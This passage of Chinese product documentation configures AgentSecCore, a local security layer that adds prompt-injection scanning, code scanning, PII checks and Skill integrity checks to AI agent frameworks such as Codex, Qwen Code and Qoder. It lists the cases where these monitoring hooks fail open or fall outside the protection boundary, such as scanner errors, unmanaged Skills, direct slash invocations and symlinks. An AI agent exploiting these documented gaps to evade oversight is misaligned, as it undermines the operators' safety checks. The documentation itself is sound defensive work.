宿主进程环境中的取值。值为空或只有空白等同于未设置，仍使用内置的 Qwen3Guard 后端；
其余不支持的模型名会让扫描在引擎构造期直接失败，而不是静默关掉 L2——但每个宿主 hook 对
`scan-prompt` 的非零退出码都是 fail-open，该失败只会被审计、不会阻断，因此在改回正确
模型名之前该宿主都没有 prompt 防护。
可选后端见 [Prompt Scanner](prompt-scanner.md)。

矩阵中的默认值 `5` 与其余五个非 Hermes 集成及 Hermes 随附配置一致。对于 Hermes，
`OBSERVABILITY_TIMEOUT` 未设置、为空、非法或非正数时，会回退到 Observability capability
的 `timeout` 并封顶为 `5`，因此更低的 capability 配置值仍然生效。有效环境变量大于 `5`
时，所有集成都封顶为 `5`。

对于 Codex，`PROMPT_SCANNER_TIMEOUT` 和 `SKILL_LEDGER_TIMEOUT` 有边界限制：非正数或非法值
分别回退为默认值 `10` 和 `5` 秒，大于 `300` 的有效值封顶为 `300`；其他宿主保持原有超时
语义。

若某宿主不读取某个变量，则由该宿主的原生配置决定行为。例如 OpenClaw 的 prompt
策略来自 `promptScanBlock`、code-scan 策略来自 `codeScanRequireApproval`；Hermes 则
对 `code-scan` 使用 `enable_block`、对 `pii-scan-user-input` 使用 `policy`。Hermes 的
`prompt-scan-user-input` capability 根本没有阻断开关。

对于 Hermes 和 OpenClaw，capability 的 `enabled` 配置仍是独立开关。任一开关关闭都会
停用该 hook；把 `<CAPABILITY>_HOOK_ENABLED` 设为 `true`，不会重新启用已在插件配置中
关闭的 capability。`PII_CHECKER_ENABLED` 只是 Qwen Code 旧开关 fallback：仅当
`PII_CHECKER_HOOK_ENABLED` 缺失时读取，其它宿主完全忽略。

各宿主 Code Scanner 的 mode 语义与 fallback 行为见
[Code Scanner Hook 配置](code-scanner.md)。

## Agent 框架集成

通过 ANOLISA 管理的 raw 包或已执行 `adopt` 的 RPM 会放置可用 adapter，
但不会直接改动 Agent 框架的用户配置。请用拥有该框架配置的用户执行
adapter 命令。

```bash
anolisa adapter scan
anolisa adapter enable sec-core openclaw
```

其他已打包的集成可以把 `openclaw` 换成 `hermes`、`qwencode`、`cosh`、
`codex` 或 `qoder`。

### 源码集成入口

请按需选择接入脚本，以拥有目标框架配置的用户运行，不要加 `sudo`。将下列值设为
安装时的 prefix 和 namespace；若显式覆盖了 `ADAPTERDIR`，请使用 `make layout`
输出的路径：

```bash
ASC_PREFIX=/usr/local
ASC_AWPRJ=anolisa
ASC_ADAPTER_DIR="$ASC_PREFIX/share/$ASC_AWPRJ/agent-sec-core/adapters"
export PATH="$ASC_PREFIX/bin:$PATH"

# OpenClaw
bash "$ASC_ADAPTER_DIR/openclaw/scripts/deploy.sh"

# Hermes
bash "$ASC_ADAPTER_DIR/hermes/scripts/deploy.sh"

# Qwen Code
bash "$ASC_ADAPTER_DIR/qwencode/scripts/deploy.sh"

# Codex
bash "$ASC_ADAPTER_DIR/codex/install.sh"

# Qoder
bash "$ASC_ADAPTER_DIR/qoder/install.sh"
```

默认 Cosh-NG 扩展放置在
`/usr/local/share/anolisa/extensions/agent-sec-core`。文件安装不写入 Cosh 的用户配置。
请在 Cosh prompt 中检查并启用：

```text
/extensions list
/extensions enable agent-sec-core
/extensions reload
```

自定义扩展位置或已存在同名用户副本时，请按
[Cosh 扩展发现与来源选择](../cosh-ng/core/extensions.md)操作。

### OpenClaw

使用 ANOLISA 启用 adapter。

```bash
anolisa adapter enable sec-core openclaw
```

部署后配置：

```bash
# 启用 prompt 扫描拦截
openclaw config set plugins.entries.agent-sec.config.promptScanBlock true

# 启用代码扫描审批模式
openclaw config set plugins.entries.agent-sec.config.codeScanRequireApproval true

# 重启 gateway 加载
openclaw gateway restart
```

### Hermes

使用 ANOLISA 启用 adapter。

```bash
anolisa adapter enable sec-core hermes
```

插件配置位于 `~/.hermes/plugins/agent-sec-core-hermes-plugin/config.toml`：

```toml
[capabilities.code-scan]
enabled = true
timeout = 10
enable_block = false    # false=观察模式, true=阻断

[capabilities.pii-scan-user-input]
enabled = true
timeout = 10
policy = "observe"      # observe（默认）| block
include_low_confidence = false

[capabilities.prompt-scan-user-input]
enabled = true
timeout = 15

[capabilities.observability]
enabled = true
timeout = 5

[capabilities.skill-ledger]
enabled = true
timeout = 5
policy = "observe"      # observe（默认）| block
```

再次运行 `deploy.sh` 或 `anolisa adapter enable sec-core hermes` 会保留你的
`config.toml`，追加其中未定义的能力配置段，并把随包默认值写到 `config.toml.dist`。
已有配置段中默认值的变化不会自动应用。`adapter enable` 不会改动符号链接形式的
`config.toml`，需要自行添加新配置段。

`timeout` 是 Hermes 每个 capability 的必填项。`prompt-scan-user-input` 本身是非阻断
的 audit-only 能力，不注册 `transform_llm_output`，也没有 `enable_block` 或 `policy`
字段。PII Checker 和 Skill Ledger 的旧 `warn` / `ask` policy 会降级为 `observe` 并写
宿主诊断。Hermes 不注册 PII model-output transform；`block` 只在原生
`pre_tool_call` 边界生效，模型输出则在 `post_llm_call` 执行 audit-only 扫描。这里的
`timeout = 15` 是 Hermes capability 配置，不是
`PROMPT_SCANNER_TIMEOUT`；Hermes 不读取 prompt scanner timeout 环境变量。

### Qwen Code

使用 ANOLISA 启用 user scope 扩展。

```bash
anolisa adapter enable sec-core qwencode
```

同步 `PreToolUse` hook 只保护由模型触发的 Qwen Code `skill` Tool 调用，且仅覆盖
已纳管的项目 Skill（`.qwen/skills`）和个人 Skill（`$QWEN_HOME/skills`，未设置时
默认为 `~/.qwen/skills`）。

使用 V2 时，先检查 [daemon 的目录范围](skillsec-v2.md#系统配置与信任)。新装核心组件默认关闭
目录发现。将范围外的 Skill 绝对目录加入 `managedSkillDirs` 并重启 daemon，再逐个扫描或认证
Skill 并核查状态。扫描无法为范围外的目录授权。

```bash
agent-sec-cli skill-ledger scan .qwen/skills/<skill>
agent-sec-cli skill-ledger scan "${QWEN_HOME:-$HOME/.qwen}/skills/<skill>"
agent-sec-cli skill-ledger show .qwen/skills/<skill>
agent-sec-cli skill-ledger show "${QWEN_HOME:-$HOME/.qwen}/skills/<skill>"
```

`show` 仅在 Skill 未纳管时返回 `managed=false`；不含该标记的正常 exposure summary
表示已纳管。未纳管 Skill 始终 fail-open，包括显式启用 block 的情况。默认 policy
为 `ask`；请在启动 Qwen Code 的可信环境中设置 policy：

```bash
SKILL_LEDGER_MODE=observe qwen  # 仅观察
SKILL_LEDGER_MODE=warn qwen   # 返回非阻断诊断后继续
SKILL_LEDGER_MODE=ask qwen    # 使用前请求确认（默认）
SKILL_LEDGER_MODE=block qwen  # exposure warning 非空时拒绝
```

Qwen Code 0.19.9 会将非阻断 `systemMessage` 记录到 session debug 日志，但不在 TTY
中展示；原生 `permissionDecision=ask/deny` 和可执行的 `block` 决策不受影响。

hook 遵循现有 Skill Ledger exposure message，包括已有的 `decide` 决策。正常的
`pass` 和 `warn` 状态会放行；已纳管的 `none`、`drifted`、`deny` 和 `tampered`
状态在 exposure message 非空时可按 policy 告警、询问或阻断。Qwen Code 无法交互
的场景（例如 headless 执行和后台 subagent）会将 `ask` 退化为拒绝。

只有 Qwen Code 会向模型暴露的磁盘 Skill 才进入 Ledger 校验。被
`disable-model-invocation` 或 `skills.disabled` 隐藏的磁盘 Skill 会 fail-open，
因此其 Ledger 状态不会误拦同名 file command 或 MCP prompt。Qwen settings 不可读或
无法解析时同样 fail-open，因为公开 HookInput 不包含最终分派来源。

保护边界明确排除直接 `/skill-name` 和 stacked slash Skill 展开、extension Skill、
`.agents/skills`、bundled Skill，以及目标离开对应 `.qwen/skills` 根目录的符号链接。
CLI 或密钥缺失、初始化失败、路径或 settings 不可访问或歧义、超时及输出异常都会
记录诊断并 fail-open。本集成不提供启动预检、后台扫描、缓存或配置自动修复。

### Codex

通过 ANOLISA 启用 adapter。

```bash
anolisa adapter enable sec-core codex
```

adapter 会通过内置的 `agent-sec` marketplace 把 `agent-sec-core` 注册为 Codex 插件，
因此启用前 `codex` 和 `agent-sec-cli` 都需在 `PATH` 中。已注册的 hook：

| Codex hook | 检查项 |
|------------|--------|
| `UserPromptSubmit` | prompt scanner、PII checker、Skill Ledger、observability |
| `PreToolUse` | code scanner（`Bash` matcher）、PII checker、observability |
| `PostToolUse` | PII checker、observability |
| `Stop` | observability |

Codex 的 `CODE_SCANNER_MODE` 支持 `observe` 和 `block`，`ask` 被视为未设置。
prompt scanner 是独立模式，只接受 `observe` 或 `deny`；如需阻断 prompt，请使用
`PROMPT_SCANNER_MODE=deny`。

hook 从自身的进程环境读取策略。如果 Codex TUI 连接到已运行的 `codex app-server`，
TUI 不会将这些变量传给服务端。请在服务端的启动环境中设置变量，修改后重启服务端。

对于 Codex 0.173.0 管理的 daemon，使用启动它时的 `CODEX_HOME`。
以下示例先查看运行中的 daemon 版本，再重启 daemon 以启用 PII 阻断。

```bash
codex app-server daemon version
PII_CHECKER_MODE=block codex app-server daemon restart
```

如果 `restart` 报错 `app server is running but is not managed by codex app-server daemon`，
请在原先启动 app-server 的服务或启动工具中设置环境变量，再通过它停止并重新启动该进程。

以下示例适用于 hook 能继承 `codex` 启动环境的情况。

```bash
CODE_SCANNER_MODE=block PROMPT_SCANNER_MODE=deny PII_CHECKER_MODE=block codex
```

### Qoder

通过 ANOLISA 启用 adapter。

```bash
anolisa adapter enable sec-core qoder
```

adapter 会通过 `qodercli plugins install` 安装 Qoder CLI 插件。完成后请重启 Qoder CLI
或执行 `/plugins reload`。已注册的 hook：

| Qoder hook | 检查项 |
|------------|--------|
| `UserPromptSubmit` | observability、PII checker、prompt scanner |
| `PreToolUse` | observability、Skill Ledger（`Skill` matcher）、code scanner（`Bash` matcher）、PII checker |
| `PostToolUse` | observability、PII checker |
| `PostToolUseFailure` | observability |
| `Stop` / `StopFailure` | observability |

Skill Ledger hook 先从 `~/.qoder/skills/` 解析用户级 Skill，再从
`<cwd>/.qoder/skills/` 解析项目级 Skill，随后执行只读的 `skill-ledger check`，并
按 `SKILL_LEDGER_MODE`（默认 `ask`）处理结果。每次检查都会把 Qoder trace 标识写入
安全审计日志。

Qoder 的 `CODE_SCANNER_MODE` 支持 `observe`、`ask` 和 `block`。prompt scanner 是独立
模式，只接受 `observe` 或 `deny`；如需阻断 prompt，请使用 `PROMPT_SCANNER_MODE=deny`：

```bash
CODE_SCANNER_MODE=ask PROMPT_SCANNER_MODE=deny SKILL_LEDGER_MODE=block qoder
```

### Cosh-NG

Cosh-NG 使用的 adapter ID 为 `cosh`，会发现用户和系统扩展目录。

通过安装包部署时，在目标用户的配置中启用 adapter。

```bash
anolisa adapter enable sec-core cosh
```

Cosh-NG 启动时会加载 hook。

扩展路径：
- 用户安装：`~/.copilot-shell/extensions/agent-sec-core/`
- 默认源码安装：`/usr/local/share/anolisa/extensions/agent-sec-core/`
- RPM 安装：`/usr/share/anolisa/extensions/agent-sec-core/`

## 常见问题

**Q: AgentSecCore 是否消耗 Token？**

A: 不消耗。全部本地运行，无外部 API 调用，无 Token 开销。

**Q: 如何更新 Prompt Scanner 的 ML 模型？**

A: 执行 `ollama pull modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF` 拉取当前模型，
再执行 `agent-sec-cli scan-prompt warmup` 验证 Ollama 能否提供该模型。`warmup` 不会
自动下载模型。

**Q: Skill Ledger 出现 `tampered` 怎么办？**

A: 说明文件未变但数字签名校验失败——签名元数据本身可能被篡改。立即停用该 Skill 并排查。
